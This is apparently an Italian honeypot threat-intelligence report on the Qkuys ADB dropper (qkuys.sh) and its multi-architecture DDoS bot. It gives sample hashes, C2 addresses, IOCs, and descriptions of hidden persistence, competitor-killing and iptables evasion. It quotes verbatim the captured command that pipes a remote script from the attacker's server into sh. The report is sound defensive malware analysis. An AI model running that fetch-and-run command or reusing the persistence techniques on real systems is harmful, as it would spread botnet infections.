# REPORT 02 — Dropper `qkuys.sh` / `.svc-mon` (28 Architetture)

> [!CAUTION]
> Script in quarantena `chmod 400` ([adb_qkuys_v1_02c6cd7f.sh](adb_qkuys_v1_02c6cd7f.sh), [adb_qkuys_v2_57ea40cf.sh](adb_qkuys_v2_57ea40cf.sh)): **sola lettura, non eseguire**.

---

## 1. Identificativi dei campioni
- **v1 (`2026-12-04 19:50:41 UTC`)**: `adb_qkuys_v1_02c6cd7f.sh` — `7,521 B` (243 righe, POSIX sh) — SHA-256: `02c6cd7f83145d8fff117abb8f2eb323cdf230073b73d3e2e31b1dae5f3c0c8f`
- **v2 (`2026-12-05 13:51:05 UTC`)**: `adb_qkuys_v2_57ea40cf.sh` — `7,676 B` (248 righe, POSIX sh) — SHA-256: `57ea40cf03227e2f34fa0373f484e29f341c6323a4e5a6b4bb24bc9dd8d3278e`
  - **Differenza in v2**: in `start_bot()` aggiunge il distacco esplicito dalla sessione (`setsid "$dst" </dev/null >/dev/null 2>&1 &` con fallback `nohup` e `disown 2>/dev/null || true`).

---

## 2. Telemetria di cattura (`AEGIS // SENTINEL`, porta `5555/tcp`)
- **IP attaccante**: **`156.224.77.10`** (`AS61112 Akile LTD / AkileCloud Network`, Central, Hong Kong)
- **C2 / Payload Server**: **`45.207.157.28:80`** (`AS61112 Akile LTD / AkileCloud Network`, Hong Kong — stesso ASN dell'attaccante)
- **Comando eseguito via ADB `shell:`** (ripetuto **6 volte** tra il `2026-12-04 19:50:40 UTC` e il `2026-12-05 06:08:03 UTC`):
  `curl -fsSL http://45.207.157.28/qkuys.sh | sh`

---

## 3. Analisi Statica Completa (`qkuys.sh`)

### A. Architetture supportate (`28` target)
`mips`, `mipsel`, `mips64`, `mips64el`, `x86`, `x86_64`, `aarch64`, `arm64`, `armv7l`, `armv6l`, `armv5l`, `armv4l`, `armv8l`, `armeb`, `aarch64_be`, `i686`, `ppc`, `ppc64`, `ppc64le`, `s390x`, `riscv64`, `riscv32`, `loongarch64`, `sh4`, `sparc`, `sparc64`, `m68k`, `arc`, `x32`.
- Prima interroga `uname -m`; se il download o il `--selftest` fallisce, itera in brute-force su tutte le 28 architetture.

### B. Download e Validazione
- Scarica `http://45.207.157.28/bot_<arch>` (con fallback automatico su `https://` e a rotazione `curl` → `wget` → `busybox wget`).
- Verifica che i primi 4 byte siano esattamente il magic ELF **`\177ELF`** tramite `dd if=... bs=4 count=1`.
- Esegue **`"<bin>" --selftest`** per confermare che il binario giri sulla CPU prima di installarlo.

### C. Bot Killer & Persistenza
- Scansiona `/proc/[0-9]*/exe` cercando bot concorrenti o vecchie istanze (`.k*`, `.svc-*`, `bot`, `bot_*`, `stress_agent`) e li termina con `kill -9`.
- Percorsi di persistenza provati in ordine:
  - `/usr/lib/.cache/.svc-mon`
  - `/var/lib/.local/.svc-daemon`
  - `/usr/lib/.config/.sys-cache`
  - `/data/local/tmp/.svc-new` *(specifico Android/ADB)*
  - `/tmp/.svc-new`, `/dev/shm/.svc-new`, `/var/tmp/.svc-new`
- Scrive il tag della sorgente (`telnet:<rand>`, `ssh:<rand>`, `manual`) in `.svc-var` e verifica l'avvio controllando `/proc/[0-9]*/exe` dopo `sleep 2`.

## 4. Aggiornamento 2026-12-26: installatore v3 con payload cifrati e nuovo server

Analisi solo statica (2026-12-28): nessun campione eseguito, nessun server contattato.

### Nuovo installatore

| `66d450caaf685624_adb_qkuys.sh` | 8551 B | `66d450caaf685624987f31e7f01ed71ee45b44e526a595fc27469b54e0855d2d` |

Rispetto a `adb_qkuys_v1/v2` (server `45[.]207[.]157[.]28`) cambiano:

- **Server**: `CNC_IP="64[.]89[.]163[.]173"`; i payload si scaricano da `http://<ip>/<nome>` (con ripiego `https` e `wget`/`busybox wget`).
- **Payload cifrati**: i file scaricati sono cifrati con **AES-256-ECB** e vengono decifrati sul bersaglio con `openssl enc -d -aes-256-ecb -K <chiave>`; la chiave di 32 byte è scritta nello script (non riportata qui). Per questo i 13 file `adb_bot_*` catturati risultano "data" per `file`.
- **28 architetture** nel selettore (`mips`, `mipsel`, `mips64`, `mips64el`, `x86`, `x86_64`, `aarch64`, `armv4l`–`armv8l`, `armeb`, `aarch64_be`, `ppc`, `ppc64`, `ppc64le`, `s390x`, `riscv32/64`, `loongarch64`, `sh4`, `sparc`, `sparc64`, `m68k`, `arc`, `x32`).
- **Variante** come argomento (`manual`, `telnet`, `ssh` con etichetta casuale di 4 byte), usata per sapere da quale vettore arriva l'infezione.
- **Persistenza e controllo di istanza**: percorsi `/usr/lib/.cache/.svc-mon`, `/var/lib/.local/.svc-daemon`, `/usr/lib/.config/.sys-cache`, `.svc-new` in `/data/local/tmp`, `/tmp`, `/dev/shm`, `/var/tmp`; lock `/usr/lib/.cache/.svc-lock`; uccide i processi il cui `/proc/<pid>/exe` è uno di questi percorsi prima di reinstallare; ignora processi `memfd:`.

### I 13 binari (decifrati offline con la chiave dello script)

Decifrati in (file locale non pubblicato) (non pubblicati; la dimensione cala di 4–16 byte per il riempimento). Tutti ELF statici, compilati con **Zig/clang 18.1.6**.

| Arch | File catturato (cifrato) | SHA-256 cifrato | SHA-256 decifrato |
|---|---|---|---|
| mips | `140a8b12926f4881_adb_bot_mips` (142384 B) | `140a8b12926f488181b694d4c83cc353cd5462e132ffb187095dda33ee9356f6` | `19962c4662dd3ba39b16dd2bff2bf13d47cce2c3337062ce0ad7b7a7b549fb96` |
| armv5l | `14116c10e476aff6_adb_bot_armv5l` (104752 B) | `14116c10e476aff69ec04c79f96937f322d12145abe0b6de7b98eccf171de223` | `c10fe42ae7a9d90e67d0116f54c6b84cc676222ded500c452e328d025ef58304` |
| riscv64 | `38b73e76f7916fd4_adb_bot_riscv64` (84544 B) | `38b73e76f7916fd48a030082098d21007e6f909ab1851c563ab2481f4202b644` | `b5e28577b6af4eb66713f0f551df00729ade40635cbb15251bf4663ee12f6f8d` |
| s390x | `641b88e678df3e4d_adb_bot_s390x` (757824 B) | `641b88e678df3e4d751f41a42a4d8347e0b152f153b00af62c2580bba8570d50` | `f3d13d22af81b1ef8053a9728d026fa530e4dadff2954740c958fe69b4107cfe` |
| x86 | `781f24402fb04812_adb_bot_x86` (99584 B) | `781f24402fb04812ea931596a2fdb818269e6d8b252081ba589d61ea67c0d80d` | `10de0a3cf78969df691c96ca4c6e9e15e37b3d773dbd0a8f2be0bbd5f388c82c` |
| aarch64 | `88f695e811d65375_adb_bot_aarch64` (98352 B) | `88f695e811d653756c4806187694988a58e5d238cad90542bee6484edf2c89fc` | `1598dcff5b817891383c1e0959d4c8a26cbfc223a1788965753d6419cc47f622` |
| arm | `961034620a467746_adb_bot_arm` (103568 B) | `961034620a467746c8a1c2d5c0a88040515e168ae2734cf09397d5922f107c1c` | `b3a35a19a21ea6a3871f75bcb9e4b3cc19311a3749618170fe045189f1ecf14b` |
| mipsel | `a6f40ca19f18f0b8_adb_bot_mipsel` (141408 B) | `a6f40ca19f18f0b8d7900d2b348e5ca42f31fb967b0de597a9e392d9da012b47` | `fa0103bb71c260b2ec07e44f3f87622844931ce5f840763e42afef2a456fc9d7` |
| armv4l | `b0be56ead3f249c6_adb_bot_armv4l` (107888 B) | `b0be56ead3f249c6de3eea313ae3d1ee63568666c9333af48f29a294d4d82dbd` | `55a4500521bd30ed9b7eb3602b1469fdebeb8851237fc58400b575011cb9510c` |
| ppc64 | `b342d4e054f45bf8_adb_bot_ppc64` (114240 B) | `b342d4e054f45bf8e2b0098b1579ac51d652762aeff386fc45842954a4f697d3` | `353213cfbb225ff43cc837d7c382b28f9858cba87299b9253b6c18a7f3baafc3` |
| mips64 | `b4e483a462b57482_adb_bot_mips64` (162320 B) | `b4e483a462b57482a333b2d4cee95dbc3affcd2ce5464a592155a1f1c4f61b20` | `df079f035eda3d7cff894ba625cc1e14ad7aab201236155b4b25c6e8763d2f21` |
| x86_64 | `d6def5d4fe5f6ed0_adb_bot_x86_64` (95728 B) | `d6def5d4fe5f6ed0d0708e0e1b7dd762b1d3ba86c6fcd8dc85ed139461fd3367` | `24dad8ab0a71dd6cf15bce892c8867a99a1e2edabd7871e37918f0c846e58f10` |
| ppc | `df43624d6e164563_adb_bot_ppc` (116640 B) | `df43624d6e164563823a9d8528c508e29587fe8a010197204c9e1b931f1be07c` | `0bbd4e046a3f27b96b8fd1464f7da371abc17369e565e90175a37b20cd41e450` |

### Il bot (decompilato su x86-64)

È la stessa famiglia **Qkuys "7.5Pro"** già descritta: handshake `hello`, risposta `PONG %s`, annuncio `AGENT %s %s %s` (identificativo, sistema, versione `7.5Pro`), nome processo falso `sshd: [guard]`, attacchi `tcp_conn`, `tcp_short`, `udp_ovh`; **l'indirizzo `64[.]89[.]163[.]173` è anche scritto in chiaro nel bot** (stesso host del server di distribuzione). Resolver incorporati `8.8.8.8`, `1.1.1.1`, `114.114.114.114`, `223.5.5.5` (legittimi, non IOC).

Persistenza propria del bot: copie `.g` in `/dev/shm`, `/usr/bin`, `/etc`, `/opt`, `/root`, `/data/local/tmp/.k`; unit `systemd` nascosta `/etc/systemd/system/.g.service` (`ExecStart=<bot> --guard`); `@reboot <bot> --guard` e `* * * * * <bot> --once` in cron; lock `/tmp/.g.lock` e `/tmp/.stress.lock`; regole `iptables -t raw … -j NOTRACK` su un mark per evitare il tracciamento delle connessioni di flood.

### Decompilazione

| File | Contenuto |
|---|---|
| `decompiled/qkuys_bot_x86_64_completo.c.xz` | tutte le 185 funzioni del bot x86-64 (`xz -9e`) |
| `decompiled/qkuys_bot_x86_64_principali.c` | 12 funzioni principali (rete, persistenza, attacchi) |
| `decompiled/qkuys_bot_x86_64.indice_funzioni.tsv` | indirizzo, righe, nome |

### IOC

| Tipo | Valore |
|---|---|
| IP | `64[.]89[.]163[.]173` (distribuzione e comando) |
| File | `.svc-mon`, `.svc-daemon`, `.sys-cache`, `.svc-lock`, `/etc/systemd/system/.g.service` |
| Stringhe | `AGENT %s %s %s`, `7.5Pro`, `sshd: [guard]` |

## 5. Aggiornamento 2026-12-28: campagna `bot169` (nuovo server `16[.]216[.]65[.]169`)

Analisi solo statica: nessun campione eseguito, nessun server contattato.

| `1bcbc5b7c7731b9c_adb_qkuys.sh` | 8526 B | `1bcbc5b7c7731b9c96a07d50405c7c824ab07fe62e1a77af4bd5b0d3c7128b67` |

Stesso installatore v3 (stessa chiave AES, non riportata) con due differenze: `CNC_IP="16[.]216[.]65[.]169"` e tutti i percorsi di persistenza rinominati con l'etichetta `b169` (`/usr/lib/.cache/.b169-lock`, `.b169a`, `.b169b`, `.b169c`, `.b169k`). Le 13 build `adb_bot169_<arch>` sono payload cifrati AES-256-ECB, decifrati offline in (file locale non pubblicato) (solo locale) e sono la stessa famiglia **7.5Pro** (Zig/clang 18.1.6): server in chiaro `16[.]216[.]65[.]169`, persistenza `.b169g`/`.b169k` in `/dev/shm`, `/etc`, `/data/local/tmp`, unit `/etc/systemd/system/.b169g.service`, annuncio `AGENT %s %s %s`, versione `7.5Pro`. Rispetto alla campagna del 2026-12-26 (13 build) cambiano solo server ed etichetta; le 13 architetture catturate sono le stesse.

| Arch | File catturato (cifrato) | SHA-256 cifrato | SHA-256 decifrato |
|---|---|---|---|
| arm | `2d9328da897c944d_adb_bot169_arm` (103600 B) | `2d9328da897c944dd2a46d2dbbb0d009ca69f7e8a413274a7e143e9b87af99b0` | `ab1ffc00a02f794dd0b6f9cf44e15afbbe2ef33d2b87dfe72e302cea7ecf9aca` |
| mips | `38f293d22776e1f2_adb_bot169_mips` (142448 B) | `38f293d22776e1f2d34b66194edcef889228ae36598397310027723a90aa8d8a` | `a6c6d73bf5dea5c9907a1b6befe0c2648587cef7c5537648c40499fca49ec3bb` |
| armv4l | `4a64455f633f8f10_adb_bot169_armv4l` (107904 B) | `4a64455f633f8f10251dffce928e42021bd97322e547f4cb10c1b90797f2e59a` | `bf5153f9deb9406c6c4dbbd701fcfbcd3c91565cc21cd47fa08a7e22803849a1` |
| armv5l | `526962f754163a0f_adb_bot169_armv5l` (104768 B) | `526962f754163a0f6a3ffeb5f2a80c80e828a5b3a5e09ad56bc44fce877dd382` | `582a1900881b0e6687e73f5b4f392af1e0236da617a32c968e7d44b6ee7f6dfb` |
| s390x | `70a8fb42de0421c9_adb_bot169_s390x` (710992 B) | `70a8fb42de0421c922f0296d0fa432fad16196931ec1938e3cd3c9c2e05d49da` | `6c6bfadea43eab02004057f3b3f28023616341a549749c895a3172bcafdc6660` |
| ppc64 | `7baa5d96e518ed51_adb_bot169_ppc64` (114384 B) | `7baa5d96e518ed515d4303f183cf07194397aeb7e7ba7d8379075dbfc3639308` | `326fc44fe05645a014a5c4dbb65b653e30f172408ad582181a73154a70236286` |
| x86_64 | `a552eb8e6603e5f0_adb_bot169_x86_64` (95760 B) | `a552eb8e6603e5f076a5609ecd89f63c2103194a3b52ff277f37fc26ddeb1e68` | `6ffb3494c56562721870ad26463c6a86d932715e7d7f1073b74b32dc061ce4fc` |
| mips64 | `a8e51acae6b1ce1b_adb_bot169_mips64` (162144 B) | `a8e51acae6b1ce1b5e48025a4df097b102a8be74fb2d23b072b9f771c33c7554` | `f0fdde2e602a571ba51649f28771158b0f4a448884efb48b6e918085a0bf5f8c` |
| aarch64 | `ad1b26fc2299bd46_adb_bot169_aarch64` (98464 B) | `ad1b26fc2299bd46129580748308d56aa090c1c571b545a30a608e47978058e8` | `04e4c41f3ad0687283e8f6e39a46b310ef3e75f3b104627baf8b73775a6de8fc` |
| mipsel | `b51160e0c9cceb40_adb_bot169_mipsel` (141456 B) | `b51160e0c9cceb403e25eff503bf6bd801d7ea1d9b24984b85fbf037ae757b74` | `fa828f7668e89b5b2a03736ed142c34d2f38e94b854a85c9bbad5bd0b74ef3bf` |
| x86 | `cdf42730de99d9f5_adb_bot169_x86` (99616 B) | `cdf42730de99d9f56ec076b4c67738cc7668cc97cecaf21ee81971aea93987bf` | `08ac6e4cf3ca7e3cc1093ef9354776fc7af2a53b34a1119dda0b937471c19a0b` |
| riscv64 | `e6fa2be2b4161093_adb_bot169_riscv64` (84640 B) | `e6fa2be2b4161093c3685200abc36daf65285175b21674a19c5e59d39b595dd6` | `84c95ccd6336bafc8d3aad105605173ed41bcdbb92fb3e13219ad01e8191d601` |
| ppc | `f9bf30691844d85d_adb_bot169_ppc` (116768 B) | `f9bf30691844d85d504c8a1c55c091f6a95e90aeeda10d66d4a9646245049788` | `61c60a319b55df4984e69f81620d81205c570d8f28545655578be583cadf87e0` |

Decompilato: `decompiled/qkuys_bot169_x86_64_completo.c.xz` (185 funzioni).

IOC: IP `16[.]216[.]65[.]169`; file `.b169a`, `.b169b`, `.b169c`, `.b169g`, `.b169k`, `.b169-lock`, `/etc/systemd/system/.b169g.service`.
